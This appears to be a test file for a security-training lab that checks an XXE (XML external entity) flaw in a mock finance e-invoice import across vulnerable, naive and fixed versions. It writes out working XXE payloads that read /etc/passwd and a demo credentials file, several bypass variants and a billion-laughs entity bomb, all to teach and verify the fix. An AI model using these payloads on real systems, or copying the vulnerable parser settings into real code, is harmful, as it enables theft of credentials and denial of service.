// A05 xxe-file-read: Finance → Supplier e-invoices, the intranet's e-invoice import. Finance pastes a supplier's XML
// invoice and gets a preview. Vulnerable parses with LIBXML_NOENT | LIBXML_DTDLOAD, so an external entity in the
// note shows a file of the server: /etc/passwd, then the payment run's SFTP credentials. Naive refuses `file://` in
// the text, but libxml takes a bare path too. Fixed parses without entity expansion or DTD loading and refuses any
// DOCTYPE; a plain invoice still previews.
import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, a05Base, closeTraceCursors, demoFence, demoFences, getPage, postForm, resetA05Intranet, traceCursor } from "./helpers.ts";
import type { PageResult } from "./helpers.ts";

const ID = "xxe-file-read";
const LESSON = "A05/xxe/invoice-import.md";
const MODES = ["vulnerable", "naive", "fixed"] as const;
type Mode = (typeof MODES)[number];
const base = (mode: Mode) => a05Base(ID, mode);

const SFTP_PASSWORD = "DEMO-BANKGIROT-SFTP-NOT-REAL"; // secret-scan:allow
const INVALID = "That is not a valid e-invoice.";
const NO_FILES = "Invoices may not point to files.";
const NO_DOCTYPE = "Invoices with a DOCTYPE are not accepted.";

const invoice = (doctype: string, note: string) =>
  `<?xml version="1.0"?>${doctype}<Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>${note}</Note></Invoice>`;
const withEntity = (system: string) => invoice(`<!DOCTYPE Invoice [<!ENTITY note SYSTEM "${system}">]>`, "&note;");

const P1 = withEntity("file:///etc/passwd");
const P2 = withEntity("file:///var/www/data/finance/bankgirot.ini");
const P3 = withEntity("/var/www/data/finance/bankgirot.ini");
const LEGIT = invoice("", "Winter boots, 30 pairs");

beforeEach(resetA05Intranet);
afterEach(closeTraceCursors);

const preview = (mode: Mode, xml: string): Promise<PageResult> => postForm(`${base(mode)}finance/import`, { xml });

/** The preview's note, as the page shows it (unescaped back), or null when the page has no preview. */
function note(r: PageResult): string | null {
  const m = /<pre class="output document invoice-note" aria-label="Note">([\s\S]*?)<\/pre>/.exec(r.text);
  if (!m) return null;
  return m[1]!.replaceAll("&lt;", "<").replaceAll("&gt;", ">").replaceAll("&quot;", '"').replaceAll("&#039;", "'").replaceAll("&amp;", "&");
}
function previews(r: PageResult, what: string): string {
  assert.equal(r.status, 200, `${what}: ${r.text.slice(0, 300)}`);
  assert.match(r.text, /<table class="invoice-preview">/, `${what}: the preview table`);
  assert.match(r.text, /<th scope="col">Supplier<\/th><th scope="col">Invoice number<\/th><th scope="col">Amount \(SEK\)<\/th>/, what);
  assert.match(r.text, /<td>Fjällgear AB<\/td><td>FG-2021-1188<\/td><td class="amount">12 450<\/td>/, what);
  assert.doesNotMatch(r.text, /<p class="alert" role="alert">/, `${what}: no refusal`);
  const n = note(r);
  assert.notEqual(n, null, `${what}: the note`);
  return n!;
}
function refused(r: PageResult, message: string, what: string): void {
  assert.equal(r.status, 400, `${what}: ${r.text.slice(0, 300)}`);
  assert.ok(r.text.includes(`<p class="alert" role="alert">${message}</p>`), `${what}: ${message}`);
  assert.doesNotMatch(r.text, /<table class="invoice-preview">/, `${what}: no preview`);
  assert.doesNotMatch(r.text, /root:x:0:0:|DEMO-BANKGIROT|nordvik-payments/, `${what}: no file content`);
}

test("the lesson's fences are the brief's: P1, P2; P2, P3; P3 and a plain invoice", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim"), [P1, P2, P2, P3, P3, LEGIT]);
  assert.deepEqual(await demoFences(LESSON, "victim-link"), []);
  assert.deepEqual(await demoFences(LESSON, "attacker-terminal"), []);
  assert.equal(await demoFence(LESSON, "victim", "file:///etc/passwd"), P1);
});

test("the import page: a textarea named xml (at most 64 KB), Preview import, quiet, with frame.js", async () => {
  for (const mode of MODES) {
    const r = await getPage(`${base(mode)}finance/import`);
    assert.equal(r.status, 200, mode);
    assert.match(r.text, /<h1>Supplier e-invoices<\/h1>/, mode);
    assert.match(r.text, new RegExp(`<form class="row-form import-form" method="post" action="/v/${ID}/${mode}/finance/import" autocomplete="off">`), mode);
    assert.match(r.text, /<textarea name="xml" rows="2" maxlength="65536" required autocomplete="off" autocapitalize="none" spellcheck="false" data-1p-ignore data-bwignore data-lpignore="true" data-form-type="other"><\/textarea>/, mode);
    assert.match(r.text, /<button type="submit">Preview import<\/button>/, mode);
    assert.match(r.text, /<a href="[^"]*finance\/import" aria-current="page">Supplier e-invoices<\/a>/, `${mode}: the sidebar`);
    assert.match(r.text, /<html lang="en" data-presenter-origin="http:\/\/127\.0\.0\.1:\d+">/, mode);
    assert.match(r.text, /<script src="\/static\/frame\.js" defer><\/script>/, mode);
    assert.doesNotMatch(r.text, /<script>|style="/, `${mode}: no inline script or style`);
    assert.equal((await getPage(`${base(mode)}finance/nothing`)).status, 404, `${mode}: other paths`);
  }
});

test("vulnerable: P1 shows root:x:0:0: in the note; P2 shows DEMO-BANKGIROT-SFTP-NOT-REAL", async () => {
  const passwd = previews(await preview("vulnerable", P1), "vulnerable P1");
  assert.match(passwd, /^root:x:0:0:root:\/root:\/bin\/bash$/m);
  assert.match(passwd, /^www-data:x:33:33:/m);
  const ini = previews(await preview("vulnerable", P2), "vulnerable P2");
  assert.equal(ini, `; Bankgirot file transfer: the weekly supplier payment run\nhost = sftp.bankgirot.example\nuser = nordvik-payments\npassword = ${SFTP_PASSWORD}\n`);
  // The bare path works on Vulnerable too (libxml takes it as a file name).
  assert.match(previews(await preview("vulnerable", P3), "vulnerable P3"), new RegExp(SFTP_PASSWORD));
  // The plain invoice previews as well.
  assert.equal(previews(await preview("vulnerable", LEGIT), "vulnerable legit"), "Winter boots, 30 pairs");
});

test("naive: P2 is refused with Invoices may not point to files.; P3 shows the password", async () => {
  refused(await preview("naive", P2), NO_FILES, "naive P2");
  refused(await preview("naive", P1), NO_FILES, "naive P1");
  refused(await preview("naive", withEntity("FILE:///etc/passwd")), NO_FILES, "naive upper case");
  assert.match(previews(await preview("naive", P3), "naive P3"), new RegExp(`^password = ${SFTP_PASSWORD}$`, "m"));
  assert.match(previews(await preview("naive", withEntity("/etc/passwd")), "naive bare passwd"), /^root:x:0:0:/m);
  assert.equal(previews(await preview("naive", LEGIT), "naive legit"), "Winter boots, 30 pairs");
});

test("fixed: P1, P2 and P3 are refused with the DOCTYPE message; the legit invoice previews Fjällgear AB and 12 450", async () => {
  for (const [name, xml] of [["P1", P1], ["P2", P2], ["P3", P3]] as const) refused(await preview("fixed", xml), NO_DOCTYPE, `fixed ${name}`);
  assert.equal(previews(await preview("fixed", LEGIT), "fixed legit"), "Winter boots, 30 pairs");
});

/** POSTs `xml` as the raw bytes given (percent-encoded), so a UTF-16 document arrives as UTF-16. */
async function previewBytes(mode: Mode, bytes: Buffer): Promise<PageResult> {
  const body = "xml=" + Array.from(bytes, (b) => `%${b.toString(16).padStart(2, "0")}`).join("");
  const res = await fetch(`${base(mode)}finance/import`, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded" }, body, signal: AbortSignal.timeout(10_000) });
  return { status: res.status, text: await res.text(), location: res.headers.get("location") ?? "", setCookies: res.headers.getSetCookie() };
}

test("fixed (Review Focus 3): parameter entities, PUBLIC ids, UTF-16, xi:include and a DOCTYPE after a comment show no file", async () => {
  const tricks: [string, string][] = [
    ["parameter entity", invoice('<!DOCTYPE Invoice [<!ENTITY % p SYSTEM "/etc/passwd"> %p;]>', "x")],
    ["external parameter DTD", invoice('<!DOCTYPE Invoice [<!ENTITY % d SYSTEM "file:///var/www/data/finance/bankgirot.ini"> %d;]>', "x")],
    ["PUBLIC id", invoice('<!DOCTYPE Invoice [<!ENTITY note PUBLIC "x" "/etc/passwd">]>', "&note;")],
    ["external subset", invoice('<!DOCTYPE Invoice SYSTEM "/var/www/data/finance/bankgirot.ini">', "x")],
    ["comment first", `<?xml version="1.0"?><!-- supplier export --><!DOCTYPE Invoice [<!ENTITY note SYSTEM "/etc/passwd">]><Invoice><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note>&note;</Note></Invoice>`],
    ["xi:include", `<?xml version="1.0"?><Invoice xmlns:xi="http://www.w3.org/2001/XInclude"><Supplier>Fjällgear AB</Supplier><Number>FG-2021-1188</Number><Amount>12450</Amount><Note><xi:include href="/etc/passwd" parse="text"/></Note></Invoice>`],
  ];
  const results: [string, PageResult][] = [];
  for (const [name, xml] of tricks) results.push([name, await preview("fixed", xml)]);
  const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(P3.replace('<?xml version="1.0"?>', '<?xml version="1.0" encoding="UTF-16"?>'), "utf16le")]);
  results.push(["UTF-16 with a BOM", await previewBytes("fixed", utf16)]);
  for (const [name, r] of results) {
    assert.doesNotMatch(r.text, /root:x:0:0:|DEMO-BANKGIROT|nordvik-payments|sftp\.bankgirot/, `fixed ${name}: no file content`);
    if (name === "xi:include") assert.equal(previews(r, name).trim(), "", `${name}: XInclude is not processed`);
    else assert.ok(r.text.includes(`<p class="alert" role="alert">${NO_DOCTYPE}</p>`) || r.text.includes(`<p class="alert" role="alert">${INVALID}</p>`), `fixed ${name}: refused (${r.status})`);
  }
  // UTF-16 really is read as UTF-16: Vulnerable expands it, so Fixed's refusal is not a decoding failure.
  assert.match(previews(await previewBytes("vulnerable", utf16), "vulnerable UTF-16"), new RegExp(SFTP_PASSWORD));
});

test("vulnerable: a billion-laughs document is refused within 2 s and /healthz.php still answers ok", async () => {
  const lol = (n: number) => `<!ENTITY lol${n} "${`&lol${n - 1};`.repeat(10)}">`;
  const doctype = `<!DOCTYPE Invoice [<!ENTITY lol0 "lol">${Array.from({ length: 9 }, (_, i) => lol(i + 1)).join("")}]>`;
  const started = Date.now();
  const r = await preview("vulnerable", invoice(doctype, "&lol9;"));
  assert.ok(Date.now() - started < 2000, `answered in ${Date.now() - started} ms`);
  refused(r, INVALID, "billion laughs");
  const health = await getPage(`${ORIGINS.intranet}/healthz.php`);
  assert.equal(health.status, 200);
  assert.equal(health.text, "ok");
});

test("every mode: the lab's bounds: no entity reaches the network or a php:// wrapper, /proc stays closed", async () => {
  for (const system of ["http://10.68.0.20:8000/oob/vulnerable/xxe", "php://filter/convert.base64-encode/resource=/etc/passwd", "/proc/self/environ", "/dev/zero", "/var/www/data/finance"]) {
    const started = Date.now();
    const r = await preview("vulnerable", withEntity(system));
    assert.ok(Date.now() - started < 2000, `${system}: ${Date.now() - started} ms`);
    assert.equal(previews(r, system), "", `${system}: nothing loaded`);
  }
});

test("bad input: empty, oversized, not XML and the wrong document are not valid e-invoices", async () => {
  refused(await preview("vulnerable", ""), INVALID, "empty");
  refused(await preview("vulnerable", "Winter boots"), INVALID, "not XML");
  refused(await preview("vulnerable", "<Order><Supplier>Fjällgear AB</Supplier></Order>"), INVALID, "not an Invoice");
  refused(await preview("vulnerable", LEGIT.replace("12450", "a lot")), INVALID, "a bad amount");
  refused(await preview("fixed", LEGIT + " ".repeat(65_537 - LEGIT.length)), "An e-invoice may be at most 64 KB.", "oversized");
  // The note is cut at 4 KB.
  assert.equal(Buffer.byteLength(previews(await preview("fixed", invoice("", "x".repeat(5000))), "long note")), 4096);
  // The posted XML is shown again, escaped.
  const again = await preview("fixed", LEGIT);
  assert.ok(again.text.includes("&lt;Supplier&gt;Fjällgear AB&lt;/Supplier&gt;"), "the textarea keeps the invoice");
  assert.ok(again.text.includes("&lt;/Invoice&gt;</textarea>"), "the textarea keeps the invoice, escaped");
});

test("the trace notes the expansion and both refusals", async () => {
  const v = await traceCursor(ID, "intranet", "vulnerable");
  await preview("vulnerable", P1);
  const expanded = await v.next((e) => e["mode"] === "vulnerable" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(expanded["detail"], "invoice import: DOCTYPE with external entity → expanded");

  const n = await traceCursor(ID, "intranet", "naive");
  await preview("naive", P2);
  const files = await n.next((e) => e["mode"] === "naive" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(files["detail"], "invoice import: refused (file://)");
  const later = await traceCursor(ID, "intranet", "naive");
  await preview("naive", P3);
  const bypass = await later.next((e) => e["mode"] === "naive" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(bypass["detail"], "invoice import: DOCTYPE with external entity → expanded");

  const f = await traceCursor(ID, "intranet", "fixed");
  await preview("fixed", P3);
  const doctype = await f.next((e) => e["mode"] === "fixed" && e["kind"] === "note" && String(e["detail"]).startsWith("invoice import:"));
  assert.equal(doctype["detail"], "invoice import: refused (DOCTYPE)");
});
